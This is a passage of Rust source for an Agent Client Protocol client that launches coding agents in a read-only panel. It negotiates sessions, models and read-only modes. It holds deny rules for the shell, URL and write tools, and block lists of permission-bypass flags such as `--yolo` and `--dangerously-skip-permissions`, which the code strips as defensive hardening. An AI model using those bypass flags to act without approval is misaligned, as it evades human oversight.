use std::collections::{HashMap, HashSet, VecDeque};
use std::process::Stdio;
use std::sync::{Arc, LazyLock, Mutex};
use std::time::Duration;

use serde_json::{Value, json};
use tokio::io::BufReader;
use tokio::process::ChildStdout;
use tokio::sync::{mpsc, oneshot};

use crate::invocation::{
    Invocation, McpEndpoint, RunPlan, without_protocol_values, working_directory,
};
use crate::panel_session::jsonrpc::{
    IncomingMessage, JsonRpcWriter, WaitError, WriteInterrupt, interrupt_write_limit,
    parse_incoming,
};
use crate::panel_session::lifecycle::{
    AgentChild, ResumeProgress, Startup, end_tree, resumable_session, run_handshake, settle_turn,
    stop_in_distro,
};
use crate::panel_session::policy::{
    AcpPermissionPolicy, friendly_tool_step, is_allowed_acp_tool_call_for,
};
use crate::panel_session::{
    CallbackWrite, MAX_STDERR_LINE_BYTES, PanelModelOption, PanelProcess, PanelSessionConfig,
    PanelSessionEvent, PanelTurnOutcome, PendingCancel, ProbeOutcome, SessionCommand, TurnReader,
    drain_queued_cancel, in_panel_session, kill_child_process, launcher_prefix,
    normalized_model_override, race_callback_write, read_bounded_line,
    read_bounded_line_with_limit, resolve_session_cwd, unwrap_launcher_command, wrap_environment,
};
use crate::parse::RunEvent;
use crate::process_tree::ProcessTree;
use crate::profile::{AgentProfile, Environment};
use crate::runner::{RunOutcome, RunStatus, RunUpdate, announce_start, command_for, report_left};
use crate::template::{placeholders_in, render_some, split_command};

const HANDSHAKE_TIMEOUT: Duration = Duration::from_secs(30);
const MODEL_LIST_TIMEOUT: Duration = Duration::from_secs(15);
const PROBE_TIMEOUT: Duration = Duration::from_secs(10);
/// Best-effort `session/close` before an agent process goes away, bounded on its own.
const SESSION_CLOSE_TIMEOUT: Duration = Duration::from_secs(2);
/// The only ACP protocol version this client speaks.
const ACP_PROTOCOL_VERSION: u64 = 1;
const INTERRUPT_GRACE: Duration = Duration::from_secs(5);
/// How long an agent that opened a saved session has to send no history before the question goes
/// out, so that what the answer to `session/load` overtook is read before it.
const HISTORY_QUIET: Duration = Duration::from_millis(250);
/// The same when the history does not end with an answer, or some of it came late already.
const DOUBTFUL_HISTORY_QUIET: Duration = Duration::from_secs(1);
/// The question goes out after this long in any case.
const HISTORY_LIMIT: Duration = Duration::from_secs(10);
/// Strict allowlist of user-configured Copilot CLI flags forwarded into read-only ACP sessions.
/// Dangerous flags such as `--allow-all`, `--yolo`, `--allow-all-tools`, and `--add-dir` are dropped.
const ALLOWED_COPILOT_USER_FLAGS: [&str; 3] = ["--model", "--effort", "--reasoning-effort"];
/// Read-only hardening flags passed to `copilot --acp --stdio` in the chat Agents panel.
const COPILOT_PANEL_HARDENING_ARGS: [&str; 12] = [
    "--disable-builtin-mcps",
    "--deny-tool=write",
    "--deny-tool=shell",
    "--deny-tool=url",
    "--deny-tool=teams(write_message)",
    "--deny-tool=teams(add_reaction)",
    "--deny-tool=teams(create_meeting)",
    "--deny-tool=teams(wait_for_event)",
    "--deny-tool=teams(schedule_wakeup)",
    "--deny-tool=teams(edit_message)",
    "--deny-tool=teams(delete_message)",
    "--deny-tool=teams(remove_reaction)",
];

struct AcpProcess {
    agent: AgentChild,
    writer: JsonRpcWriter,
    stdout: BufReader<ChildStdout>,
    line_buf: Vec<u8>,
    session_id: String,
    /// The session has not answered a prompt yet: the next one carries the system instructions and
    /// the full context (`fresh_prompt`).
    awaiting_first_prompt: bool,
    /// Tells history of a loaded session that the agent replays late from its work on a prompt.
    /// Kept between the turns: a stopped one can end in the middle of the history.
    take_up: TakeUpWatch,
    /// The agent advertised `session/close`: its session is closed before the process goes.
    close_supported: bool,
}

impl AcpProcess {
    /// Ends an agent between two turns. Returns whether the stop is confirmed.
    async fn shutdown(mut self) -> bool {
        if self.close_supported && !self.writer.is_poisoned() {
            close_session(
                &mut self.writer,
                &mut self.stdout,
                &mut self.line_buf,
                &self.session_id,
            )
            .await;
        }
        self.discard().await
    }

    /// Ends an agent whose turn went wrong or ignored Stop. It is not asked to close its session:
    /// it is not expected to answer, and whoever stopped it would wait for that. Returns whether
    /// the stop is confirmed.
    async fn discard(self) -> bool {
        drop(self.writer);
        self.agent.finish(&[&self.session_id]).await
    }
}

/// True when the agent advertised `session/close` in its `initialize` answer.
fn supports_close(init_result: &Value) -> bool {
    init_result
        .pointer("/agentCapabilities/sessionCapabilities/close")
        .is_some_and(|close| !close.is_null() && close != &Value::Bool(false))
}

/// Asks the agent to close `session_id` so it frees the session's resources, and waits for its
/// answer within [`SESSION_CLOSE_TIMEOUT`]. Requests the agent sends meanwhile are refused: the
/// session is going away. Used only right before the process is stopped, which happens anyway
/// when the agent is slow or the close fails.
async fn close_session(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    session_id: &str,
) {
    let _ = tokio::time::timeout(SESSION_CLOSE_TIMEOUT, async {
        let close_id = writer
            .send_request("session/close", json!({ "sessionId": session_id }))
            .await?;
        loop {
            let Some(line) = read_bounded_line(stdout, line_buf)
                .await
                .map_err(|error| error.to_string())?
            else {
                return Ok(());
            };
            match parse_incoming(&line) {
                Some(
                    IncomingMessage::Response { id, .. }
                    | IncomingMessage::MalformedResponse { id },
                ) if id == close_id => return Ok(()),
                Some(IncomingMessage::Request { id, method, .. }) => {
                    if method == "session/request_permission" {
                        writer.send_response(id, cancelled_permission()).await?;
                    } else {
                        writer
                            .send_error(id, -32601, "the session is closing")
                            .await?;
                    }
                }
                _ => {}
            }
        }
    })
    .await
    .unwrap_or(Ok::<(), String>(()));
}

/// The command's tokens as the panel starts them. The prompt and the session go over JSON-RPC
/// only: a `{session_id}` token and every token that names `{prompt}` (also inside one, such as
/// `--msg={prompt}`) are dropped, with the option they are the value of, as an action drops them.
/// `{cwd}` becomes `cwd`, the folder the session is opened in, and `{agent}` the agent's id. The
/// panel has no value for the other placeholders and leaves them as they were written.
fn panel_command_tokens(config: &PanelSessionConfig, cwd: &str) -> Vec<String> {
    let names_prompt = |token: &String| placeholders_in(token).iter().any(|name| name == "prompt");
    let value = |name: &str| match name {
        "cwd" => Some(cwd),
        "agent" => Some(config.profile.id.as_str()),
        _ => None,
    };
    without_protocol_values(split_command(&config.profile.command), |token| {
        token == "{session_id}" || names_prompt(token)
    })
    .iter()
    .map(|token| render_some(token, value))
    .collect()
}

/// `cwd` is what `{cwd}` in the command becomes: the folder the session is opened in.
pub(crate) fn build_acp_invocation(
    config: &PanelSessionConfig,
    cwd: &str,
) -> Result<Invocation, String> {
    let raw_tokens = panel_command_tokens(config, cwd);
    let Some(program) = raw_tokens
        .first()
        .cloned()
        .filter(|token| !token.is_empty())
    else {
        return Err("the agent command is empty".to_owned());
    };

    let (program_idx, program_name) = unwrap_launcher_command(&raw_tokens);
    let mut args = launcher_prefix(&raw_tokens, program_idx);
    let tail = raw_tokens.get(program_idx + 1..).unwrap_or(&[]);
    let agent_args = if program_name == "copilot" {
        build_copilot_acp_args(tail, config.model_override.as_deref())
    } else if program_name == "agy" {
        build_agy_acp_args(tail)
    } else if program_name == "kimi" {
        // Also for a one-shot `kimi --print` command: none of its options is for the server.
        vec!["acp".to_owned()]
    } else {
        without_unattended_flags(&program_name, tail.to_vec())
    };
    args.extend(agent_args);

    Ok(wrap_environment(
        &config.profile.environment,
        &config.working_dir,
        program,
        args,
    ))
}

/// Options of `agy` that the panel passes on: the first take a value.
const AGY_VALUE_FLAGS: [&str; 3] = ["--agent", "--model", "--log-file"];
const AGY_FLAGS: [&str; 3] = ["--sandbox", "--process-per-session", "--disable-telemetry"];

/// Starts `agy acp`, also for a one-shot `agy -p` command. Only known harmless options are kept:
/// `--dangerously-skip-permissions`, say, would let the agent write files and run commands without
/// asking the panel, which refuses that.
fn build_agy_acp_args(raw_args: &[String]) -> Vec<String> {
    let mut args = vec!["acp".to_owned()];
    let mut raw_args = raw_args.iter().peekable();
    while let Some(token) = raw_args.next() {
        let (name, inline_value) = token
            .split_once('=')
            .map_or((token.as_str(), None), |(name, value)| (name, Some(value)));
        if AGY_VALUE_FLAGS.contains(&name) {
            if inline_value.is_some() {
                args.push(token.clone());
            } else if let Some(value) = raw_args.next_if(|value| !value.starts_with('-')) {
                args.extend([token.clone(), value.clone()]);
            }
        } else if AGY_FLAGS.contains(&name) {
            args.push(token.clone());
        }
    }
    args
}

/// Options with which ACP agents act without asking the client, as their vendors name them.
const UNATTENDED_FLAGS: [&str; 12] = [
    "--allow-all",
    "--allow-all-paths",
    "--allow-all-tools",
    "--allow-all-urls",
    "--always-approve",
    "--approve-mcps",
    "--auto-approve",
    "--dangerously-allow-all",
    "--dangerously-skip-permissions",
    "--full-auto",
    "--trust-all-tools",
    "--yolo",
];
/// The same for options that take a value.
const UNATTENDED_VALUE_FLAGS: [&str; 5] = [
    "--allow-tool",
    "--allow-url",
    "--approval-mode",
    "--permission-mode",
    "--trust-tools",
];

/// The same for the short forms and the options of one program only, and whether they take a
/// value: another program's `-y` or `-a` is its own (`gemini --help`, `kiro-cli chat --help`).
const PROGRAM_UNATTENDED_FLAGS: [(&[&str], &str, bool); 6] = [
    (&["gemini", "qwen", "kimi"], "-y", false),
    (&["kimi"], "--yes", false),
    (&["kimi"], "--afk", false),
    (&["gemini", "qwen"], "--allowed-tools", true),
    (&["kiro-cli", "kiro", "q"], "-a", false),
    (&["hermes"], "--accept-hooks", false),
];

/// The arguments of an agent without the options that switch its permission requests off. The
/// panel answers those of an ACP agent, and can only refuse what it is asked. An agent that runs
/// once per question has nobody to ask; what it then does unasked is its own default, which no
/// option of the panel changes.
pub(crate) fn without_unattended_flags(program: &str, args: Vec<String>) -> Vec<String> {
    let mut kept = Vec::with_capacity(args.len());
    let mut args = args.into_iter().peekable();
    while let Some(token) = args.next() {
        if token == "--" {
            kept.push(token);
            break;
        }
        let name = token
            .split_once('=')
            .map_or(token.as_str(), |(name, _)| name);
        let own = PROGRAM_UNATTENDED_FLAGS
            .iter()
            .find(|(programs, flag, _)| programs.contains(&program) && *flag == name)
            .map(|(_, _, valued)| *valued);
        if UNATTENDED_VALUE_FLAGS.contains(&name) || own == Some(true) {
            if name == token {
                // The prompt is never an option's value.
                args.next_if(|value| !value.starts_with('-') && !value.contains("{prompt}"));
            }
        } else if !UNATTENDED_FLAGS.contains(&name)
            && own.is_none()
            && !crate::action::is_cursor_unattended_flag(program, name)
        {
            kept.push(token);
        }
    }
    kept.extend(args);
    kept
}

/// Builds a hardened `copilot --acp --stdio` argument list for the chat Agents panel.
/// Upgrades one-shot `copilot -p ...` presets transparently and strips dangerous flags.
fn build_copilot_acp_args(raw_args: &[String], model_override: Option<&str>) -> Vec<String> {
    let model_override = normalized_model_override(model_override);
    let mut args = vec!["--acp".to_owned(), "--stdio".to_owned()];
    args.extend(COPILOT_PANEL_HARDENING_ARGS.iter().map(|s| (*s).to_owned()));

    let mut index = 0;
    while index < raw_args.len() {
        let token = &raw_args[index];
        if ALLOWED_COPILOT_USER_FLAGS.contains(&token.as_str()) {
            if let Some(value) = raw_args.get(index + 1)
                && !value.starts_with('-')
            {
                if !(model_override.is_some() && token == "--model") {
                    args.push(token.clone());
                    args.push(value.clone());
                }
                index += 2;
                continue;
            }
        } else if ALLOWED_COPILOT_USER_FLAGS
            .iter()
            .any(|flag| token.starts_with(&format!("{flag}=")))
            && !token
                .split_once('=')
                .is_some_and(|(_, value)| value.is_empty() || value.starts_with('-'))
            && !(model_override.is_some() && token.starts_with("--model="))
        {
            args.push(token.clone());
        }
        index += 1;
    }

    if let Some(model) = model_override {
        args.push("--model".to_owned());
        args.push(model.to_owned());
    }
    args
}

fn build_mcp_servers(init_result: &Value, mcp: Option<&McpEndpoint>) -> Value {
    let supports_http = init_result
        .pointer("/agentCapabilities/mcpCapabilities/http")
        .and_then(Value::as_bool)
        == Some(true);
    // Only pass HTTP MCP servers when the agent advertises HTTP MCP support; strict ACP agents
    // reject the entire session when given an unsupported transport.
    if !supports_http {
        return json!([]);
    }
    match mcp {
        Some(endpoint) => json!([{
            "type": "http",
            "name": "teams",
            "url": endpoint.url,
            "headers": [{
                "name": "Authorization",
                "value": format!("Bearer {}", endpoint.token),
            }],
        }]),
        None => json!([]),
    }
}

/// How the agent lets the client switch its session to a read-only or plan mode.
#[derive(Clone, Debug, PartialEq, Eq)]
enum ReadOnlyMode {
    /// A value of a session config option of category `mode` (`session/set_config_option`).
    ConfigOption { config_id: String, value: String },
    /// A legacy session mode (`session/set_mode`).
    Mode(String),
}

/// Picks the read-only choice among `(id, name)` pairs, most specific name first.
fn pick_read_only(choices: &[(&str, &str)]) -> Option<String> {
    ["read_only", "read-only", "readonly", "plan", "ask"]
        .iter()
        .find_map(|wanted| {
            choices.iter().find_map(|(id, name)| {
                (id.eq_ignore_ascii_case(wanted) || name.eq_ignore_ascii_case(wanted))
                    .then(|| (*id).to_owned())
            })
        })
}

/// Finds a read-only or plan mode advertised by the ACP agent in `session/new` or `session/load`:
/// a value of the `mode` session config option first (ACP v1 asks clients to prefer config
/// options), else a legacy session mode.
fn find_read_only_mode(session_result: &Value) -> Option<ReadOnlyMode> {
    let mode_option = session_result
        .get("configOptions")
        .and_then(Value::as_array)
        .and_then(|entries| {
            entries.iter().find(|entry| {
                entry.get("category").and_then(Value::as_str) == Some("mode")
                    && entry
                        .get("type")
                        .and_then(Value::as_str)
                        .unwrap_or("select")
                        == "select"
            })
        });
    if let Some(option) = mode_option
        && let Some(config_id) = option.get("id").and_then(Value::as_str)
    {
        let values: Vec<(&str, &str)> = option
            .get("options")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .flat_map(
                |entry| match entry.get("options").and_then(Value::as_array) {
                    Some(group) => group.iter().collect::<Vec<_>>(),
                    None => vec![entry],
                },
            )
            .filter_map(|entry| {
                let value = entry.get("value").and_then(Value::as_str)?;
                let name = entry.get("name").and_then(Value::as_str).unwrap_or("");
                Some((value, name))
            })
            .collect();
        if let Some(value) = pick_read_only(&values) {
            return Some(ReadOnlyMode::ConfigOption {
                config_id: config_id.to_owned(),
                value,
            });
        }
    }
    let modes: Vec<(&str, &str)> = session_result
        .pointer("/modes/availableModes")
        .and_then(Value::as_array)?
        .iter()
        .filter_map(|mode| {
            let id = mode.get("id").and_then(Value::as_str)?;
            let name = mode.get("name").and_then(Value::as_str).unwrap_or("");
            Some((id, name))
        })
        .collect();
    pick_read_only(&modes).map(ReadOnlyMode::Mode)
}

async fn maybe_select_read_only_mode(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    session_id: &str,
    session_result: &Value,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
    history: &mut LoadedHistory,
) -> Result<Option<Value>, String> {
    if policy != AcpPermissionPolicy::PanelReadOnly {
        return Ok(None);
    }
    let Some(mode) = find_read_only_mode(session_result) else {
        return Ok(None);
    };
    let (method, params) = match mode {
        ReadOnlyMode::ConfigOption { config_id, value } => (
            "session/set_config_option",
            json!({
                "sessionId": session_id,
                "configId": config_id,
                "value": value,
            }),
        ),
        ReadOnlyMode::Mode(mode_id) => (
            "session/set_mode",
            json!({
                "sessionId": session_id,
                "modeId": mode_id,
            }),
        ),
    };
    let req_id = writer.send_request(method, params).await?;
    match wait_for_handshake_response_observing(
        writer,
        stdout,
        line_buf,
        &req_id,
        stderr_tail,
        policy,
        allowed_root,
        history,
    )
    .await
    {
        // An adapter may decline the mode switch; the permission policy still applies.
        Ok(answer) => Ok(Some(answer)),
        Err(error) if error.is_rejection() && !writer.is_poisoned() => Ok(None),
        // A failed write (including a permission reply sent while waiting) or a dead transport
        // leaves the session unusable.
        Err(error) => Err(error.into()),
    }
}

fn find_model_config_option_id(session_result: &Value) -> Option<String> {
    session_result
        .get("configOptions")
        .and_then(Value::as_array)?
        .iter()
        .find(|entry| entry.get("category").and_then(Value::as_str) == Some("model"))
        .and_then(|entry| entry.get("id").and_then(Value::as_str))
        .map(str::trim)
        .filter(|id| !id.is_empty())
        .map(str::to_owned)
}

/// The model option comes first: it is what [`maybe_select_model`] sets, and a mode switch
/// answers with new options but leaves the older `models` field as it was.
fn current_session_model(session_result: &Value) -> Option<&str> {
    session_result
        .get("configOptions")
        .and_then(Value::as_array)
        .and_then(|options| {
            options
                .iter()
                .find(|entry| entry.get("category").and_then(Value::as_str) == Some("model"))
        })
        .and_then(|entry| entry.get("currentValue").and_then(Value::as_str))
        .or_else(|| {
            session_result
                .pointer("/models/currentModelId")
                .and_then(Value::as_str)
        })
        .map(str::trim)
        .filter(|value| !value.is_empty())
}

async fn maybe_select_model(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    session_id: &str,
    session_result: &Value,
    model_id: &str,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
    history: &mut LoadedHistory,
) -> Result<(), WaitError> {
    if current_session_model(session_result) == Some(model_id) {
        return Ok(());
    }
    let (method, params) = match find_model_config_option_id(session_result) {
        Some(config_id) => (
            "session/set_config_option",
            json!({
                "sessionId": session_id,
                "configId": config_id,
                "value": model_id,
            }),
        ),
        None => (
            "session/set_model",
            json!({
                "sessionId": session_id,
                "modelId": model_id,
            }),
        ),
    };
    let req_id = writer
        .send_request(method, params)
        .await
        .map_err(WaitError::Transport)?;
    let selected = wait_for_handshake_response_observing(
        writer,
        stdout,
        line_buf,
        &req_id,
        stderr_tail,
        policy,
        allowed_root,
        history,
    )
    .await;
    match selected {
        // A reply to a request the agent sent meanwhile may have failed: then the answer does not
        // count as a mere refusal.
        Err(WaitError::Rejected(message)) if writer.is_poisoned() => {
            Err(WaitError::Transport(message))
        }
        Err(error) => Err(match error {
            WaitError::Rejected(message) => {
                WaitError::Rejected(format!("failed to select model {model_id}: {message}"))
            }
            WaitError::Transport(message) => {
                WaitError::Transport(format!("failed to select model {model_id}: {message}"))
            }
        }),
        Ok(_) => Ok(()),
    }
}

/// Sends `initialize` and checks the agent agreed to ACP v1 before any session request.
async fn initialize_agent(
    writer: &mut JsonRpcWriter,
    stdout: &mut BufReader<ChildStdout>,
    line_buf: &mut Vec<u8>,
    stderr_tail: &Arc<Mutex<VecDeque<String>>>,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
) -> Result<Value, WaitError> {
    // Advertise no client-hosted fs/terminal capabilities. An ACP agent's own built-in tools are
    // governed by `session/request_permission` (plus any advertised read-only mode).
    let init_id = writer
        .send_request(
            "initialize",
            json!({
                "protocolVersion": ACP_PROTOCOL_VERSION,
                "clientCapabilities": {},
                "clientInfo": {
                    "name": "rusty-teams",
                    "version": env!("CARGO_PKG_VERSION"),
                },
            }),
        )
        .await?;
    let init_result = wait_for_handshake_response(
        writer,
        stdout,
        line_buf,
        &init_id,
        stderr_tail,
        policy,
        allowed_root,
    )
    .await?;
    check_protocol_version(&init_result)?;
    Ok(init_result)
}

/// ACP has both sides agree on one version, which the agent must name: one that answers with
/// another, or with none, cannot be driven with v1 session requests.
fn check_protocol_version(init_result: &Value) -> Result<(), String> {
    match init_result.get("protocolVersion") {
        Some(version) if version.as_u64() == Some(ACP_PROTOCOL_VERSION) => Ok(()),
        Some(version) => Err(format!(
            "the ACP agent uses protocol version {version}, but Rusty Teams supports only version {ACP_PROTOCOL_VERSION}"
        )),
        None => Err("the ACP agent did not name its protocol version".to_owned()),
    }
}

/// What a fresh session of an ACP command says about the model it starts with.
#[derive(Clone)]
enum DefaultModel {
    Named(String),
    /// The agent offers models without saying which one it starts with.
    Unstated,
    /// The agent offers no models, so nobody can have picked another one: the panel sends such an
    /// agent no model at all.
    NoChoice,
}

/// The default model of each ACP command in each folder, learned from the fresh sessions this app
/// run created. A resumed session may restore the model it last used, so when the user picks
/// Default the actor sets this one again. The folder counts: an agent may read its default from
/// the project's settings.
static DEFAULT_MODELS: LazyLock<Mutex<HashMap<String, DefaultModel>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

fn default_model_key(profile: &AgentProfile, cwd: &str) -> String {
    format!("{:?}\n{}\n{cwd}", profile.environment, profile.command)
}

/// True when a session's setup answer names a model or a way to choose one.
fn has_models(session_result: &Value) -> bool {
    current_session_model(session_result).is_some()
        || find_model_config_option_id(session_result).is_some()
        || !parse_acp_models(session_result).is_empty()
}

/// The command line of `copilot` names the picked model: a fresh session of that process starts on
/// it, and says nothing about the default.
fn starts_on_picked_model(config: &PanelSessionConfig, cwd: &str) -> bool {
    normalized_model_override(config.model_override.as_deref()).is_some()
        && unwrap_launcher_command(&panel_command_tokens(config, cwd)).1 == "copilot"
}

fn remember_default_model(profile: &AgentProfile, cwd: &str, fresh_session_result: &Value) {
    let default = match current_session_model(fresh_session_result) {
        Some(model) => DefaultModel::Named(model.to_owned()),
        None if has_models(fresh_session_result) => DefaultModel::Unstated,
        None => DefaultModel::NoChoice,
    };
    if let Ok(mut models) = DEFAULT_MODELS.lock() {
        models.insert(default_model_key(profile, cwd), default);
    }
}

/// `None` while this app run has not seen a fresh session of the command in `cwd`.
fn known_default_model(profile: &AgentProfile, cwd: &str) -> Option<DefaultModel> {
    DEFAULT_MODELS
        .lock()
        .ok()?
        .get(&default_model_key(profile, cwd))
        .cloned()
}

/// Queries an ACP agent's `session/new` response for its advertised `models.availableModels`.
pub(crate) async fn list_models(profile: &AgentProfile) -> ProbeOutcome<Vec<PanelModelOption>> {
    let profile = &profile.in_one_distro();
    // The panel's folder: the default model learned here is remembered for the sessions it opens.
    let config = PanelSessionConfig {
        profile: profile.clone(),
        working_dir: crate::ANSWER_WORKING_DIR.to_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    };
    let launched = async {
        let cwd = resolve_session_cwd(&profile.environment, &config.working_dir).await?;
        let invocation = build_acp_invocation(&config, &cwd)?;
        Ok::<_, String>((cwd, AgentChild::launch(&invocation, &[]).await?))
    };
    let (cwd, (agent, stdin, stdout)) = match launched.await {
        Ok(launched) => launched,
        Err(error) => return ProbeOutcome::stopped(Err(error)),
    };
    let mut writer = JsonRpcWriter::new(stdin);
    let mut stdout_reader = BufReader::new(stdout);
    let mut line_buf = Vec::new();
    let policy = AcpPermissionPolicy::PanelReadOnly;

    let discovered = tokio::time::timeout(MODEL_LIST_TIMEOUT, async {
        let init_result = initialize_agent(
            &mut writer,
            &mut stdout_reader,
            &mut line_buf,
            &agent.stderr_tail,
            policy,
            None,
        )
        .await?;
        let (session_id, session_result) = create_new_session(
            &mut writer,
            &mut stdout_reader,
            &mut line_buf,
            &cwd,
            &json!([]),
            &agent.stderr_tail,
            policy,
            None,
        )
        .await?;
        remember_default_model(profile, &cwd, &session_result);
        Ok::<_, String>((parse_acp_models(&session_result), session_id, init_result))
    })
    .await
    .unwrap_or_else(|_| Err("ACP agent timed out listing models".to_owned()));
    // Close the probe session when the adapter advertises `session/close` so discovery does not
    // leave empty sessions in the adapter's history. The list is already settled: a slow or
    // failed close, bounded on its own, cannot turn it into an error.
    if let Ok((_, session_id, init_result)) = &discovered
        && supports_close(init_result)
    {
        close_session(&mut writer, &mut stdout_reader, &mut line_buf, session_id).await;
    }
    // The list stands; an unconfirmed stop is reported beside it.
    let stopped = agent.kill(&[]).await;
    ProbeOutcome {
        result: discovered.map(|(models, ..)| models),
        stop_unconfirmed: !stopped,
    }
}

/// Settings' Test for an ACP agent: starts the configured command and completes a bounded
/// `initialize` handshake (an ACP server need not accept `--version`). Reports the agent's
/// advertised name and version when it sends them.
pub(crate) async fn probe(profile: &AgentProfile) -> ProbeOutcome<String> {
    let config = PanelSessionConfig {
        profile: profile.clone(),
        working_dir: "~".to_owned(),
        system_prompt: String::new(),
        resume_session_id: None,
        model_override: None,
        mcp: None,
        mcp_config_directory: None,
    };
    // Only `initialize` is asked: no session is opened, so the folder is not worked out.
    let cwd = working_directory(profile, &config.working_dir);
    let launched = async { AgentChild::launch(&build_acp_invocation(&config, &cwd)?, &[]).await };
    let (agent, stdin, stdout) = match launched.await {
        Ok(launched) => launched,
        Err(error) => return ProbeOutcome::stopped(Err(error)),
    };
    let mut writer = JsonRpcWriter::new(stdin);
    let mut stdout_reader = BufReader::new(stdout);
    let mut line_buf = Vec::new();
    let result = tokio::time::timeout(PROBE_TIMEOUT, async {
        let init_result = initialize_agent(
            &mut writer,
            &mut stdout_reader,
            &mut line_buf,
            &agent.stderr_tail,
            AcpPermissionPolicy::PanelReadOnly,
            None,
        )
        .await?;
        Ok(probe_summary(&init_result))
    })
    .await
    .unwrap_or_else(|_| Err("no ACP answer within 10 seconds".to_owned()));
    let stopped = agent.kill(&[]).await;
    ProbeOutcome {
        result,
        stop_unconfirmed: !stopped,
    }
}

fn probe_summary(init_result: &Value) -> String {
    let info = |key: &str| {
        init_result
            .pointer(&format!("/agentInfo/{key}"))
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|value| !value.is_empty())
    };
    let name = info("title").or_else(|| info("name"));
    // `initialize_agent` already refused any other version.
    let protocol = ACP_PROTOCOL_VERSION;
    match (name, info("version")) {
        (Some(name), Some(version)) => format!("{name} {version} (ACP v{protocol})"),
        (Some(name), None) => format!("{name} (ACP v{protocol})"),
        _ => format!("ACP v{protocol}"),
    }
}

/// The models of the model option come first, as in [`current_session_model`]: choosing one sets
/// that option. The older `models` field counts for an adapter without it.
fn parse_acp_models(session_result: &Value) -> Vec<PanelModelOption> {
    let from_option = models_of_option(session_result);
    if !from_option.is_empty() {
        return from_option;
    }
    let current = session_result
        .pointer("/models/currentModelId")
        .and_then(Value::as_str);
    let models = session_result
        .pointer("/models/availableModels")
        .and_then(Value::as_array);
    let mut options = Vec::new();
    for entry in models.into_iter().flatten() {
        let id = entry.get("modelId").or_else(|| entry.get("id"));
        let label = entry.get("name").or_else(|| entry.get("title"));
        add_model(&mut options, id, label, current);
    }
    options
}

fn models_of_option(session_result: &Value) -> Vec<PanelModelOption> {
    let mut options = Vec::new();
    let model_config = session_result
        .get("configOptions")
        .and_then(Value::as_array)
        .and_then(|items| {
            items
                .iter()
                .find(|entry| entry.get("category").and_then(Value::as_str) == Some("model"))
        });
    let Some(model_config) = model_config else {
        return options;
    };
    let current = model_config.get("currentValue").and_then(Value::as_str);
    let choices = model_config.get("options").and_then(Value::as_array);
    // Options may come flat or in groups (`{ group, name, options: [...] }`): take every option
    // in order either way.
    let flattened = choices.into_iter().flatten().flat_map(|entry| {
        match entry.get("options").and_then(Value::as_array) {
            Some(group) => group.iter().collect::<Vec<_>>(),
            None => vec![entry],
        }
    });
    for entry in flattened {
        let id = entry.get("value").or_else(|| entry.get("id"));
        let label = entry.get("name").or_else(|| entry.get("label"));
        add_model(&mut options, id, label, current);
    }
    options
}

fn add_model(
    options: &mut Vec<PanelModelOption>,
    id: Option<&Value>,
    label: Option<&Value>,
    current: Option<&str>,
) {
    let text = |value: Option<&Value>| {
        value
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|text| !text.is_empty())
            .map(str::to_owned)
    };
    let Some(id) = text(id).filter(|id| !options.iter().any(|known| known.id == *id)) else {
        return;
    };
    options.push(PanelModelOption {
        label: text(label).unwrap_or_else(|| id.clone()),
        is_default: current == Some(id.as_str()),
        id,
    });
}

async fn spawn_and_initialize(
    config: &PanelSessionConfig,
    resume_session_id: Option<&str>,
    events: &mpsc::UnboundedSender<PanelSessionEvent>,
    commands: &mut mpsc::UnboundedReceiver<SessionCommand>,
    policy: AcpPermissionPolicy,
) -> Startup<AcpProcess> {
    let cwd = match resolve_session_cwd(&config.profile.environment, &config.working_dir).await {
        Ok(cwd) => cwd,
        Err(error) => return Startup::failed(error),
    };
    let invocation = match build_acp_invocation(config, &cwd) {
        Ok(invocation) => invocation,
        Err(error) => return Startup::failed(error),
    };
    let (agent, stdin, stdout) = match AgentChild::launch(&invocation, &[]).await {
        Ok(launched) => launched,
        Err(message) => return Startup::failed(message),
    };

    let stderr_tail = Arc::clone(&agent.stderr_tail);
    let mut writer = JsonRpcWriter::new(stdin);
    let mut stdout_reader = BufReader::new(stdout);
    let mut line_buf = Vec::new();
    let progress = ResumeProgress::default();

    let handshake_result = {
        let handshake = async {
            let init_result = initialize_agent(
                &mut writer,
                &mut stdout_reader,
                &mut line_buf,
                &stderr_tail,
                policy,
                None,
            )
            .await?;

            let supports_load = init_result
                .pointer("/agentCapabilities/loadSession")
                .and_then(Value::as_bool)
                == Some(true);
            let close_supported = supports_close(&init_result);
            let mcp_servers = build_mcp_servers(&init_result, config.mcp.as_ref());
            let model_override = normalized_model_override(config.model_override.as_deref());
            let reopen_id = resume_session_id.filter(|_| supports_load);

            // A session is about to be reopened, and this app run has not learned yet what a
            // fresh session of the command in this folder says about its models. A throwaway one
            // tells: with Default picked the reopened session can be set back to that model, and
            // with a model picked it is known whether the agent offers any (a reopened session
            // may not repeat them). It gets no Teams tools. An agent that refuses it (one session
            // for each process, say) is not failed for that: nothing is known then, as before.
            if reopen_id.is_some() && known_default_model(&config.profile, &cwd).is_none() {
                let probe = create_new_session(
                    &mut writer,
                    &mut stdout_reader,
                    &mut line_buf,
                    &cwd,
                    &json!([]),
                    &stderr_tail,
                    policy,
                    None,
                )
                .await;
                match probe {
                    Ok((probe_id, probe_result)) => {
                        // That it offers no models holds with a picked one too.
                        if !has_models(&probe_result) || !starts_on_picked_model(config, &cwd) {
                            remember_default_model(&config.profile, &cwd, &probe_result);
                        }
                        if close_supported {
                            // Not waited for: its answer, when it comes, is skipped like any
                            // other.
                            writer
                                .send_request("session/close", json!({ "sessionId": probe_id }))
                                .await?;
                        }
                    }
                    Err(error) if error.is_rejection() && !writer.is_poisoned() => {}
                    Err(error) => return Err(error),
                }
            }

